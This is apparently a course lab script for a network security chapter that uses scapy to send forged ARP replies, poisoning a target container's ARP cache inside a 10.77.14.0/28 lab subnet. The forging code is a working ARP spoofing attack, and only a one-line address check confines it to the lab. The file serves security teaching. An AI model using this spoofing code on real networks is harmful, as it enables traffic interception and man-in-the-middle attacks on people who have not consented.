"""실험망 안의 한 컨테이너에게 거짓 ARP 응답을 보낸다(netsec 14장).
사용법: python3 /lab/poison.py 속일대상IP 속일대상MAC 사칭할IP 횟수
"이 사칭할IP는 내 MAC에 있다"고 속일대상에게 알린다. 대상은 모두 실험망(10.77.14.0/28) 안이어야 한다.
"""
import sys
from scapy.all import ARP, Ether, sendp

victim_ip, victim_mac, spoof_ip, count = sys.argv[1], sys.argv[2], sys.argv[3], int(sys.argv[4])
for ip in (victim_ip, spoof_ip):
    if not ip.startswith("10.77.14."):
        sys.exit("실험망(10.77.14.0/28) 안의 주소만 쓴다")
my_mac = open("/sys/class/net/eth0/address").read().strip()
pkt = Ether(dst=victim_mac, src=my_mac) / ARP(op=2, psrc=spoof_ip, hwsrc=my_mac, pdst=victim_ip, hwdst=victim_mac)
sendp(pkt, count=count, inter=0.2, iface="eth0", verbose=False)
print(f"{victim_ip}에게 \"{spoof_ip}는 {my_mac}\"라고 {count}번 보냄")
